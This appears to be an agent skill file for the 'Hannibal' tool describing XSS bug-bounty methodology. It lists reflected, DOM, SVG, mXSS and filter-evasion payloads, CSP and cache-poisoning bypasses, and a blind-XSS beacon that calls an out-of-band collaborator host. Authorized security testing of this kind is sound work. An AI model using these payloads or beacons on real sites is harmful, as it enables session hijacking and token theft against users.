---
name: hunt-xss
description: 'Hunts cross-site scripting (XSS) on web apps — any place user input is
  reflected into HTML, processed by a JS framework, or stored for later display:
  search fields, URL/UTM/redirect parameters, form inputs, headers (User-Agent/Referer),
  file-upload names, profile/bio/label fields, and markdown/wiki/email renderers.
  Covers reflected, stored, and DOM-based XSS, blind XSS with mandatory out-of-band
  confirmation, sink analysis (innerHTML/document.write/eval/location.hash), context
  detection (HTML/attribute/JS/URL), sanitizer and mXSS bypasses (math+style, svg+style),
  SVG/file-upload XSS, CSP bypass (JSONP gadgets, unsafe-inline, base-tag), polyglots,
  cache poisoning into stored XSS, and postMessage/OAuth-fragment token theft chains.
  Use when testing a reflected parameter, hunting XSS, analyzing a DOM sink, validating
  a blind/stored XSS candidate, or bypassing a CSP. Activates for ?q=/?search=/?redirect=/
  ?utm_source= parameters, innerHTML/location.hash sinks, SVG uploads, Burp Collaborator,
  and javascript: links. Synergy with Hannibal''s params_xss dork category.

  '
domain: cybersecurity
subdomain: web-application-security
tags:
- XSS
- reflected-xss
- stored-xss
- DOM-xss
- blind-xss
- CSP-bypass
- sanitizer-bypass
- mXSS
- SVG-upload
- out-of-band
- bug-bounty
- ATT&CK-T1190
- ATT&CK-T1059.007
- OWASP-A03
version: 1.0.0
author: 'uphiago (recon-skills, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1190
- T1059.007
owasp:
- A03:2021-Injection
related_skills:
- hunt-idor
- hunt-sqli
- hunt-ssrf
---
# Hunt: Cross-Site Scripting (XSS)

## When to Use

Use this skill when the target reflects user input into HTML, processes it in a JavaScript
framework, or stores it for later display. XSS is the foundational client-side class — it
enables session hijacking, token theft, phishing, and account takeover. Every form, search
field, URL parameter, file upload, and user-controlled field is a candidate.

Value is highest where JS execution runs in a privileged context, persists across victims, or
escalates scope. Priority targets:

- Admin panels and authenticated dashboards (`*/admin`, `*/settings`) — session hijack with
  elevated privileges
- Payment / sign-in / OAuth pages — token theft and credential harvesting at platform scale
- Stored XSS in collaborative features (wikis, markdown renderers, issue trackers, labels) —
  one payload infects every viewer
- Shared SaaS tenant surfaces (`*.myshopify.com`) — cross-tenant bleed
- SVG / file-upload endpoints — frequently bypass CSP and sanitization at once
- Help/documentation sites — looser sanitization, trusted user perception

**Authorization:** only test in-scope targets under a written engagement. Stored and blind XSS
fire in *other people's* browsers — plant beacons only where in-scope staff/users will view
them, never seed payloads that could execute against real customers outside scope, and avoid
destructive payloads. Confirm domains and subdomains are in scope before storing anything.

## Prerequisites

- An out-of-band (OOB) listener: **Burp Collaborator** or `interactsh-client` — mandatory for
  blind/stored cases.
- A real, current browser (Chrome/Firefox latest) to validate execution — Burp echoing a
  payload is not execution.
- Unique random canary markers (8+ chars, no English/protocol words) for reflection testing.
- Burp Proxy/Repeater to map reflection points across params, headers, and uploads.

## The OOB / Browser Gate (read first — non-negotiable)

**Blind and stored XSS claims require an out-of-band callback; every XSS claim requires
execution in a real browser.** A payload echoed in Burp is not a finding.

**NOT confirmation:**
- The payload appears in the response **HTML-encoded** (`&lt;script&gt;`) or URL-encoded
  (`%22onclick%3D`) — that is correct output encoding, not injection. The browser does **not**
  URL-decode inside HTML attribute values; `%22` stays literal in the DOM.
- A WAF/request-validator returned a different status for your `<` — that's noise, not XSS.
- An `alert(1)` screenshot with no statement of what it *represents* in terms of access.

**IS confirmation:**
- A request to your unique Collaborator subdomain (sub-tagged per sink) arrives after the
  payload was stored/reflected/queued — for stored XSS, possibly hours/days later when a
  privileged user views the resource. The firing UA is a real browser, not a backend HTTP client.
- The payload executes in a current browser on the target origin (you can read `document.cookie`
  / call a same-origin API), not just echo back.

**Workflow:** choose a unique marker → confirm it isn't already in the baseline page → identify
the output context → fire the payload → confirm execution in a browser and/or an OOB callback.
Zero callbacks + no browser execution ⇒ retract, even if the string reflects.

## Workflow

### Step 1 — Map every reflection point
Spider the target; record each place input lands in HTML output. Prioritize URL/UTM/redirect
params, form fields, headers (`User-Agent`, `Referer`), upload names/contents, and API fields
rendered in the UI.

### Step 2 — Classify the type
Reflected (URL param → response), Stored (DB → later render), or DOM-based (JS reads
URL/storage → DOM sink). Each needs different delivery.

### Step 3 — Probe context with a clean canary
Send a harmless unique marker to see what's escaped and which context you're in:
```html
cpmark987"bbb'ccc<ddd>eee`fff
```
**Marker discipline:** search the baseline (no-marker) response for your marker first — if it
appears naturally (e.g. the word `javascript` in every page's links) it's a false-positive
trap. This single check kills ~80% of bogus reflection reports.

### Step 4 — Reflected payloads by context
```
# HTML body          ?q=<svg onload=alert(document.domain)>     ?q="><script>alert(1)</script>
# Attribute escape   " onmouseover="alert(1)        ' onmouseover='alert(1)
# URL/redirect        ?redirect=javascript:alert(document.domain)
```

### Step 5 — DOM XSS sink analysis
Grep JS bundles for sources flowing into sinks, then drive them from the URL:
```javascript
// Sources: location.hash / location.search / document.referrer
// Sinks:   innerHTML / document.write / eval / setTimeout(string) / $(...).html()
location.hash = '#"><img src=x onerror=alert(1)>'
```

### Step 6 — SVG and file-upload vectors
Upload an SVG carrying script; SVG is XML and many sanitizers pass it through, and CSP often
doesn't cover `image/svg+xml` responses:
```html
<svg xmlns="http://www.w3.org/2000/svg"><script>alert(document.domain)</script></svg>
```
When served same-origin (`target.com/uploads/<hash>.svg`), the JS holds full session-cookie
access.

### Step 7 — Sanitizer / mXSS bypass
Probe dangerous allowlisted-tag combinations that mutate on re-parse:
```html
<math><style><img src=x onerror=alert(1)></style></math>
<svg><style><img src=x onerror=alert(1)></style></svg>
```

### Step 8 — Markdown / renderer vectors
```markdown
[Click me](javascript:alert(document.domain))
```
Test wiki/README/diagram (Kroki/Mermaid/PlantUML) pipelines and `javascript:`/`data:` schemes
in href/src.

### Step 9 — Plant blind-XSS beacons
Seed OOB payloads in fields a privileged user may later view, sub-tagged per sink:
```html
<svg onload="fetch('//bxss-errfield.<collab>.oastify.com/x')>
```
Good planting spots: error messages, `?Source=`/`?ReturnUrl=`, login username (audit logs),
`User-Agent`/`Referer` (SOC dashboards), registration emails, upload filenames. Keep the
listener open for days.

### Step 10 — CSP bypass & cache poisoning
With CSP present, hunt JSONP on allowed domains, `unsafe-inline` in `style-src`, `<base>`
injection, and SVG that escapes `script-src`. Test whether a reflected payload is **cached**
(CDN, `Cache-Control: public`) via an unkeyed input (`X-Forwarded-Host`) — turning reflected
into stored-equivalent for every edge visitor.

### Step 11 — Validate in a real browser
Always confirm in current Chrome/Firefox before reporting — many payloads echo in Burp but die
to CSP, framework auto-escaping, context mismatch, or parser differences. (No shipping browser
has an "XSS auditor"; Chrome's was removed in v78 / Oct 2019 — never blame one.)

## Bypass Reference

```html
# Filter evasion        <ScRiPt>...</ScRiPt>   <svg/onload=alert(1)>   <img src=x onerror=alert(1)>
# HTML5 event handlers   <body onpageshow=alert(1)>  <input autofocus onfocus=alert(1)>
                         <details open ontoggle=alert(1)>  <video src=x onerror=alert(1)>
# Entity-encoded scheme  &#106;avascript:...   &#x6A;avascript:...   (in href values)
# JS string obfuscation  <svg onload=eval(atob('YWxlcnQoMSk='))>   <script>alert(1)</script>
# Redirect-based         ?next=javascript://%0aalert(1)   ?next=javascript&colon;alert(1)
```
CSP bypass: SVG upload (own CSP context), JSONP on `*.googleapis.com`-class allowed domains,
`<base>` to redirect script sources, `unsafe-inline`/`unsafe-eval` in `style-src`.

Detect reflection quickly:
```bash
curl -sk "https://target.com/search?q=cpmark987" | grep -i "cpmark987"
curl -sk "https://target.com/page?utm_source=cpmark987" | grep -i "cpmark987"
```

## Validation Gate (before reporting)

Confirm all three — the grounding gate:

1. **What can the attacker do now?** State the concrete access, not "an alert appears": "I read
   `document.cookie`, which holds the auth token used for all admin API calls," or "I call
   `/settings/email` with the victim's cookies." Name the terminal action.
2. **What does the victim lose?** Something real — session control (ATO), sensitive data
   (cookies/CSRF tokens/PII), money, or trust (credential phishing). For an unauthenticated
   public page, quantify what that browser is exposed to.
3. **Reproducible in 10 minutes from scratch?** A self-contained PoC URL or step sequence that
   fires in a current browser with no special config. If it needs an outdated browser or a
   specific extension, it won't be accepted.

Severity discipline: do not file XSS as Critical without demonstrating terminal impact (ATO /
token exfil / privilege escalation); file Medium otherwise.

## Key Concepts

| Term | Definition |
|------|-----------|
| **Reflected XSS** | Input echoed straight into the response of the same request |
| **Stored XSS** | Input persisted, then rendered to other users later (highest blast radius) |
| **DOM XSS** | Client-side JS reads a source (`location.hash`) into a sink (`innerHTML`) — server may never see it |
| **Blind XSS** | Stored XSS firing in an unseen context (admin/SOC); confirmed only via OOB callback |
| **mXSS** | Markup safe to the sanitizer that mutates into executable HTML when the browser re-parses it |
| **CSP bypass** | Executing JS despite a Content-Security-Policy (SVG context, JSONP gadget, `unsafe-inline`) |

## Tools & Systems

- **Burp Collaborator / interactsh** — OOB DNS+HTTP listeners; the only reliable blind/stored proof
- **A real browser (Chrome/Firefox latest)** — mandatory execution check; Burp echo isn't enough
- **Burp Proxy/Repeater** — map reflections across params, headers, and uploads
- **DOM Invader / source-grep** — trace `location.*` sources into `innerHTML`/`eval` sinks

## Common Pitfalls

- **Calling an HTML-encoded reflection "XSS."** `&lt;script&gt;` is escaping; `%22` in an
  attribute stays literal — the browser doesn't URL-decode there (see the OOB/Browser Gate).
- **Reporting Burp echoes without browser execution.** CSP, auto-escaping, and context mismatch
  kill many echoed payloads — always validate live.
- **Lazy markers.** `test`/`payload`/`javascript` collide with page content and fabricate
  reflections — use unique random strings and check the baseline.
- **Stopping at `alert(1)`.** No statement of access ⇒ low/N/A; demonstrate cookie/token theft
  or a state change.
- **Self-XSS in your own session.** Stored XSS that only fires for you is not submittable —
  show it firing for another viewer, or chain CSRF/cache to deliver it.

## Related Skills & Chains

- **hunt-idor** — a filename-controlled download IDOR can inject a response-header XSS; stored
  XSS viewed by a privileged user composes with membership/role IDOR for takeover.
- **hunt-sqli** — second-order SQLi that writes into a rendered field plants stored XSS; both
  are injection-class output failures.
- **hunt-ssrf** — XSS in a headless/PDF renderer runs in a network-privileged context, bridging
  client-side execution into SSRF reach.
- Pairs with Hannibal's dork `params_xss` category: dorks surface candidate `?q=`/`?search=`/
  `?redirect=` reflection parameters; this skill confirms and exploits them.

---
*Adapted under MIT from the `recon-skills` project (github.com/uphiago/recon-skills),
re-authored into Hannibal's skill format. Methodology synthesized from public bug-bounty
disclosures; see the source repo for the full report citations.*
